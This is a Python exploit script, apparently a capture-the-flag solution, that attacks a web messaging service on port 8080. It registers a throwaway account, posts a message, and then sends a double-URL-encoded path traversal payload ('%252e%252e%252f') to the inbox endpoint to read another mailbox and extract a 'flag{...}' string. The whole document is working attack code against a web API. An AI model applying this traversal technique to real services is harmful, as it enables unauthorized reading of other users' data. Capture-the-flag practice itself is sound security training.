#!/usr/bin/env python3
import base64, json, random, re, sys, urllib.request, urllib.error

def http(url, data=None, auth=None):
    req = urllib.request.Request(url, method="POST" if data else "GET")
    if auth:
        req.add_header("Authorization", "Basic " + base64.b64encode(auth.encode()).decode())
    if data:
        req.data = json.dumps(data).encode()
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()

def main():
    if len(sys.argv) < 2:
        print("usage: python3 v1_traversal.py <ip>")
        return 1
    base = f"http://{sys.argv[1]}:8080"
    login = f"v{random.randrange(10**8)}"
    pin = f"p{random.randrange(10**8)}"
    auth = f"{login}:{pin}"
    http(base + "/api/register", {"login": login, "pin": pin, "phone": "1234567890"})
    http(base + "/api/messages", {"title": "w", "audio_b64": "QUJD", "box": "w"}, auth)
    st, body = http(base + "/api/inbox?box=%252e%252e%252f%252e%252e%252fmail", auth=auth)
    if st != 200:
        print(f"[-] traversal: {st}")
        return 1
    for item in json.loads(body).get("items", []):
        m = re.search(r"flag\{[^}]+\}", item.get("title", ""))
        if m:
            print(m.group(0))
            return 0
    print("[-] no flag")
    return 1

if __name__ == "__main__":
    sys.exit(main())
